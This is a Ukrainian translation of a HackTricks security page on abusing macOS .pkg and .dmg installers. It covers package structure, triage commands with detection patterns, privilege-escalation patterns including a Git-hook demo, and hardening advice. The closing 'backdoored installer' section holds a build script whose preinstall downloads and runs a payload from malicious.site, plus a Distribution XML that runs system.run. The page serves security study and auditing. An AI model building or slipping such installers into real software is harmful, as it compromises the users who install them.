# <span class="translation-source-anchor" id="зловживання-macos-installers"></span><span class="translation-source-anchor" id="macos-installers-abuse"></span>Зловживання інсталяторами macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="базова-інформація-про-pkg"></span><span class="translation-source-anchor" id="pkg-basic-information"></span>Основна інформація про Pkg

**Пакет інсталятора** macOS (також відомий як файл `.pkg`) — це формат файлів, який macOS використовує для **розповсюдження програмного забезпечення**. Ці файли схожі на **коробку, що містить усе необхідне програмному забезпеченню** для правильного встановлення та роботи.

Сам файл пакета — це архів, у якому міститься **ієрархія файлів і каталогів, які буде встановлено на цільовому** комп’ютері. Він також може містити **скрипти** для виконання завдань до та після встановлення, як-от налаштування конфігураційних файлів або очищення старих версій програмного забезпечення.

### <span class="translation-source-anchor" id="структура-package"></span><span class="translation-source-anchor" id="package-structure"></span>Структура пакета

<figure><img src="../../../images/Pasted Graphic.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption></figcaption></figure>

- **Дистрибутив (xml)**: налаштування (назва, текст привітання…) і перевірки скриптів/інсталяції
- **PackageInfo (xml)**: інформація, вимоги до інсталяції, місце встановлення, шляхи до скриптів для запуску
- **Перелік матеріалів (bom)**: список файлів для інсталяції, оновлення або видалення з дозволами для файлів
- **Payload (архів CPIO, стиснений gzip)**: файли для інсталяції в `install-location` із PackageInfo
- **Скрипти (архів CPIO, стиснений gzip)**: скрипти до та після інсталяції й інші ресурси, що розпаковуються в тимчасовий каталог для виконання.

### <span class="translation-source-anchor" id="decompress"></span>Розпакування

```bash
# Tool to directly get the files inside a package
pkgutil --expand "/path/to/package.pkg" "/path/to/out/dir"

# Get the files in a more manual way
mkdir -p "/path/to/out/dir"
cd "/path/to/out/dir"
xar -xf "/path/to/package.pkg"

# Decompress also the CPIO gzip compressed ones
cat Scripts | gzip -dc | cpio -i
cpio -i < Scripts
```

Щоб переглянути вміст інсталятора, не розпаковуючи його вручну, можна також скористатися безкоштовним інструментом [**Suspicious Package**](https://mothersruin.com/software/SuspiciousPackage/).

### <span class="translation-source-anchor" id="корисні-скорочення-для-статичного-triage"></span><span class="translation-source-anchor" id="static-triage-shortcuts"></span>Швидкі прийоми статичного тріажу

Якщо мета — аналіз, спробуйте **спочатку не відкривати пакет за допомогою `Installer.app`**. Деякі пакети можуть виконувати код щойно відкриється Installer (наприклад, через `system.run()` або модулі інсталятора), тому вилучення вмісту офлайн зазвичай є безпечнішим початком.

```bash
PKG="Suspicious.pkg"
OUT="/tmp/pkg-audit"

# Preserve Distribution, scripts, resources and nested component pkgs
pkgutil --expand-full "$PKG" "$OUT"

# Signature / policy checks
pkgutil --check-signature "$PKG"
spctl -a -vv -t install "$PKG"

# Quick hunting: scripts, BOM contents and interesting primitives
find "$OUT" -type f \( -name preinstall -o -name postinstall \) -print -exec head -n 1 {} \;
find "$OUT" -type f \( -name Bom -o -name '*.bom' \) -exec lsbom -pf {} \; 2>/dev/null
xmllint --format "$OUT/Distribution" 2>/dev/null | sed -n '1,200p'
rg -n 'system\.(run|runOnce)|<script>|launchctl|osascript|curl|chmod 4[0-7]{3}|sudo -u |\$USER|\$HOME|/tmp/|/var/tmp/' "$OUT"
```

## <span class="translation-source-anchor" id="dmg-basic-information"></span>Базова інформація про DMG

Файли DMG, або Apple Disk Images, — це формат файлів, який Apple macOS використовує для образів дисків. Файл DMG по суті є **образом диска, який можна змонтувати** (він містить власну файлову систему), і містить необроблені блокові дані, зазвичай стиснуті, а іноді й зашифровані. Коли ви відкриваєте файл DMG, macOS **монтує його так, ніби це фізичний диск**, даючи змогу отримати доступ до його вмісту.

> [!CAUTION]
> Зверніть увагу, що інсталятори **`.dmg`** підтримують **так багато форматів**, що в минулому деякі з них, які містили вразливості, використовували для отримання **виконання коду ядра**.

### <span class="translation-source-anchor" id="структура-disk-image"></span><span class="translation-source-anchor" id="disk-image-structure"></span>Структура образу диска

<figure><img src="../../../images/image (225).png" alt=""><figcaption></figcaption></figure>

Ієрархія файлу DMG може відрізнятися залежно від вмісту. Однак DMG-файли застосунків зазвичай мають таку структуру:

- Верхній рівень: це корінь образу диска. Часто він містить застосунок і, можливо, посилання на теку Applications.
  - Застосунок (.app): це власне застосунок. У macOS застосунок зазвичай є пакетом, що містить багато окремих файлів і тек, з яких складається застосунок.
  - Посилання на Applications: це ярлик на теку Applications у macOS. Його призначення — спростити встановлення застосунку. Щоб установити застосунок, можна перетягнути файл .app на цей ярлик.

## <span class="translation-source-anchor" id="privesc-через-abuse-pkg"></span><span class="translation-source-anchor" id="privesc-via-pkg-abuse"></span>Підвищення привілеїв через зловживання pkg

### <span class="translation-source-anchor" id="виконання-з-публічних-директорій"></span><span class="translation-source-anchor" id="execution-from-public-directories"></span>Виконання з публічних каталогів

Якщо скрипт перед або після встановлення виконує файл, наприклад **`/var/tmp/Installerutil`**, а зловмисник може замінити цей файл, він може підвищити привілеї, коли інсталятор його викличе. У згаданих доповідях і покрокових інструкціях показано варіанти цього шаблону небезпечного використання зовнішніх скриптів.<sup>[[1]](#references)</sup><sup>[[3]](#references)</sup><sup>[[4]](#references)</sup>

<figure><img src="../../../images/Pasted Graphic 5.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption><p><a href="https://www.youtube.com/watch?v=kCXhIYtODBg">https://www.youtube.com/watch?v=kCXhIYtODBg</a></p></figcaption></figure>

### AuthorizationExecuteWithPrivileges

Це [публічна функція](https://developer.apple.com/documentation/security/1540038-authorizationexecutewithprivileg), яку викликають кілька інсталяторів і засобів оновлення, щоб **виконати щось від імені root**. Ця функція приймає як параметр **шлях** до **файлу**, який потрібно **виконати**; однак, якщо зловмисник зможе **змінити** цей файл, він зможе **зловживати** його виконанням із правами root, щоб **підвищити привілеї**.

```bash
# Breakpoint in the function to check which file is loaded
(lldb) b AuthorizationExecuteWithPrivileges
# You could also check FS events to find this misconfig
```

Щоб дізнатися більше, перегляньте цю доповідь: [https://www.youtube.com/watch?v=lTOItyjTTkw](https://www.youtube.com/watch?v=lTOItyjTTkw)<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="зловживання-environment-і-shebang"></span><span class="translation-source-anchor" id="environment-and-shebang-abuse"></span>Зловживання середовищем і shebang

Сучасні вразливості PackageKit показали, що скрипти інсталяторів часто виконуються як **довірений код із правами root**, водночас зберігаючи поблизу контрольований зловмисником контекст. Під час аудиту пакетів постачальників звертайте особливу увагу на:

- Оболонки-інтерпретатори, як-от `#!/bin/zsh` / `#!/bin/bash`
- Виклики на кшталт `sudo -u $USER`, `launchctl asuser` або будь-яку логіку, що довіряє `$USER`, `$HOME`, `PATH`, `TMPDIR` чи відносним шляхам
- Інтерпретатори, відмінні від оболонок, які можуть завантажувати контрольовані користувачем файли ініціалізації чи бібліотеки

```bash
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec sh -c 'printf "\n### %s\n" "$1"; head -n 1 "$1"' sh {} \;
rg -n '^#!/bin/(zsh|bash)|sudo -u |launchctl asuser|\$USER|\$HOME|PATH=|/usr/bin/env ' /tmp/target-pkg
```

Для помилки PackageKit 2024 року, пов’язаної з кореневим середовищем (успадкуванням `~/.zshenv` / `~/.bash*` під час встановлення, ініційованого користувачем), див. [загальну сторінку про підвищення привілеїв у macOS](../macos-privilege-escalation.md). Якщо пакет **підписаний Apple**, та сама помилка у скрипті може стати **релевантною для SIP/TCC**, оскільки `system_installd` може мати `com.apple.rootless.install.heritable`; див. [сторінку про SIP](../macos-security-protections/macos-sip.md).<sup>[[5]](#references)</sup><sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="стани-як-вхідні-дані-та-неявні-callbacks"></span><span class="translation-source-anchor" id="stateful-inputs-and-implicit-callbacks"></span>Вхідні дані зі станом і неявні зворотні виклики

Не обмежуйте перевірку очевидною ін’єкцією команд. Скрипт root `preinstall`/`postinstall` може перетнути межу довіри щоразу, коли використовує **стан, який існував до встановлення**: передбачувані файли в `/tmp` або `/var/tmp`, наявне дерево встановлення, доступне для запису користувачу, файли конфігурації, метадані репозиторію або ім’я користувача, яке згодом передають `chown`.<sup>[[9]](#references)[[10]](#references)</sup>

Два нещодавні недоліки в інсталяторі Homebrew ілюструють варіанти, придатні для повторного використання:

- **Власник, вибраний зловмисником:** перевизначення користувача пакета зчитувалося з передбачуваного `/var/tmp/.homebrew_pkg_user.plist` без перевірки власника, режиму доступу, ACL, стану символічного посилання чи походження файла. Користувач із низькими привілеями міг вибрати власний обліковий запис, і пізніший root `postinstall` рекурсивно передавав йому право власності на дерево Homebrew і кеш. Це була помилка призначення привілеїв, а не ін’єкція в оболонку.<sup>[[9]](#references)</sup>
- **Зворотні виклики інструментів із наявного дерева:** root `postinstall` запускав `git checkout` у межах встановлення, яке навмисно було доступне для запису його звичайному користувачу. Тому розміщення виконуваного файла `.git/hooks/post-checkout` перетворювало подальше оновлення пакета через GUI/MDM на виконання коду від імені root. На шляху Intel злиття запакованого каталогу `.git` із наявним репозиторієм також зберігало додані зловмисником хуки.<sup>[[10]](#references)</sup>

Другий примітив легко змоделювати під час санкціонованого тестування; спрацює він лише тоді, коли вразливий привілейований інсталятор згодом виконає операцію Git, здатну запускати хуки.<sup>[[10]](#references)</sup>

```bash
repo=/path/to/user-writable/install
mkdir -p "$repo/.git/hooks"
cat > "$repo/.git/hooks/post-checkout" <<'EOF'
#!/bin/sh
id > /tmp/pkg-post-checkout-context
EOF
chmod +x "$repo/.git/hooks/post-checkout"
# Wait for the privileged .pkg install/upgrade; do not invoke it as root just to test.
```

Розгорніть вкладені пакети та зіставте кожне контрольоване зловмисником джерело з привілейованим приймачем. Окрім безпосереднього виконання, шукайте парсери, зміни власника та інструменти з механізмами плагінів/хуків.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
PKG=Target.pkg
OUT=$(mktemp -d)
pkgutil --expand-full "$PKG" "$OUT"
grep -RniE '(/var/tmp|/tmp|defaults[[:space:]]+read|PlistBuddy|chown[[:space:]]+-R)' "$OUT"
grep -RniE '(^|[;&|[:space:]])(git|svn|hg|npm|pip|ruby|python)[[:space:]]' "$OUT"
grep -RniE '(checkout|reset|submodule|hooksPath|GIT_(DIR|CONFIG)|PYTHONPATH|RUBYOPT)' "$OUT"
```

Для посилення захисту перемістіть привілейовані вхідні дані до проміжного каталогу, що належить root, і перевіряйте кожен шлях безпосередньо перед використанням (звичайний файл, очікувані власник і режим доступу, відсутність небезпечних ACL і проходження без переходу за символічними посиланнями). Не змінюйте рекурсивно власника від імені недовіреної особи. Якщо Git має працювати з уже наявним деревом, явно вимкніть зворотні виклики (наприклад, `git -c core.hooksPath=/dev/null ...`) або атомарно замініть метадані репозиторію перед викликом Git.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="execution-by-mounting"></span>Виконання через монтування

Якщо інсталятор записує дані в `/tmp/fixedname/bla/bla`, можна **створити монтування** поверх `/tmp/fixedname` з параметром noowners, щоб **змінювати будь-який файл під час інсталяції** й зловживати процесом інсталяції.

Прикладом цього є **CVE-2021-26089**, за допомогою якої вдалося **перезаписати періодичний скрипт**, щоб отримати виконання від імені root. Щоб дізнатися більше, перегляньте доповідь: [**OBTS v4.0: «Гора помилок» (Mount(ain) of Bugs) — Csaba Fitzl**](https://www.youtube.com/watch?v=jSYPazD4VcE)<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pkg-як-malware"></span><span class="translation-source-anchor" id="pkg-as-malware"></span>pkg як шкідливе ПЗ

### <span class="translation-source-anchor" id="порожній-payload"></span><span class="translation-source-anchor" id="empty-payload"></span>Порожнє корисне навантаження

Можна просто створити файл **`.pkg`** зі **скриптами до та після встановлення**, не додаючи жодного справжнього корисного навантаження, окрім шкідливого ПЗ у скриптах.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="js-in-distribution-xml"></span>JS у Distribution xml

У файл **distribution xml** пакета можна додати теги **`<script>`**. Код у них буде виконано, і він зможе **виконувати команди** за допомогою **`system.run`**:

<figure><img src="../../../images/image (1043).png" alt=""><figcaption></figcaption></figure>

У пакетах Distribution це зазвичай залежить від того, чи дозволяє файл `Distribution` верхнього рівня зовнішні скрипти, наприклад за допомогою `allow-external-scripts="true"`. Тому недостатньо перевірити лише `preinstall` / `postinstall`: сам **XML-файл Distribution** може містити хуки `installation-check` / `volume-check` і прямі шляхи виконання `system.run()` / `system.runOnce()`.

```bash
xmllint --format Distribution | sed -n '1,200p'
rg -n 'allow-external-scripts|system\.(run|runOnce)|installation-check|volume-check|function ' Distribution
```

### <span class="translation-source-anchor" id="backdoored-installer"></span>Інсталятор із бекдором

Шкідливий інсталятор, що використовує скрипт і код JS усередині dist.xml

```bash
# Package structure
mkdir -p pkgroot/root/Applications/MyApp
mkdir -p pkgroot/scripts

# Create preinstall scripts
cat > pkgroot/scripts/preinstall <<EOF
#!/bin/bash
echo "Running preinstall script"
curl -o /tmp/payload.sh http://malicious.site/payload.sh
chmod +x /tmp/payload.sh
/tmp/payload.sh
exit 0
EOF

# Build package
pkgbuild --root pkgroot/root --scripts pkgroot/scripts --identifier com.malicious.myapp --version 1.0 myapp.pkg

# Generate the malicious dist.xml
cat > ./dist.xml <<EOF
<?xml version="1.0" encoding="utf-8"?>
<installer-gui-script minSpecVersion="1">
    <title>Malicious Installer</title>
    <options allow-external-scripts="true" customize="allow" require-scripts="true"/>
    <script>
        <![CDATA[
        function installationCheck() {
            if (system.isSandboxed()) {
                my.result.title = "Cannot install in a sandbox.";
                my.result.message = "Please run this installer outside of a sandbox.";
                return false;
            }
            return true;
        }
        function volumeCheck() {
            return true;
        }
        function preflight() {
            system.run("/path/to/preinstall");
        }
        function postflight() {
            system.run("/path/to/postinstall");
        }
        ]]>
    </script>
    <choices-outline>
        <line choice="default">
            <line choice="myapp"/>
        </line>
    </choices-outline>
    <choice id="myapp" title="MyApp">
        <pkg-ref id="com.malicious.myapp"/>
    </choice>
    <pkg-ref id="com.malicious.myapp" installKBytes="0" auth="root">#myapp.pkg</pkg-ref>
</installer-gui-script>
EOF

# Build final
productbuild --distribution dist.xml --package-path myapp.pkg final-installer.pkg
```



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [DEF CON 27 - Розпакування PKG: погляд усередину пакетів інсталятора Macos і поширені недоліки безпеки](https://www.youtube.com/watch?v=iASSG0_zobQ)
- [2] [OBTS v4.0: «Дикий світ інсталяторів macOS» — Tony Lambert](https://www.youtube.com/watch?v=Eow5uNHtmIg)
- [3] [DEF CON 27 - Розпакування PKG: погляд усередину пакетів інсталятора MacOS](https://www.youtube.com/watch?v=kCXhIYtODBg)
- [4] [RedTeamRecipe — Red Team-тестування macOS: експлуатація пакетів інсталятора](https://redteamrecipe.com/macos-red-teaming?utm_source=pocket_shared#heading-exploiting-installer-packages)
- [5] [CVE-2024-27822: підвищення привілеїв через PackageKit у macOS](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [6] [Обхід SIP за допомогою пакетів, підписаних Apple](https://www.l3harris.com/newsroom/editorial/2024/03/breaking-sip-apple-signed-packages)
- [7] [OBTS v4.0: «Гора помилок» — Csaba Fitzl](https://www.youtube.com/watch?v=jSYPazD4VcE)
- [8] [DEF CON 25 - Patrick Wardle — Смерть від тисячі інсталяторів у macOS — і все зламано!](https://www.youtube.com/watch?v=lTOItyjTTkw)
- [9] [Інсталятор Homebrew для macOS довіряє контрольованому користувачем файлу plist package-user](https://github.com/Homebrew/brew/security/advisories/GHSA-59v8-x8q4-px5c)
- [10] [Виконання коду з правами root через Git-хуки в postinstall macOS PKG](https://github.com/Homebrew/brew/security/advisories/GHSA-6689-q779-c33m)
{{#include ../../../banners/hacktricks-training.md}}
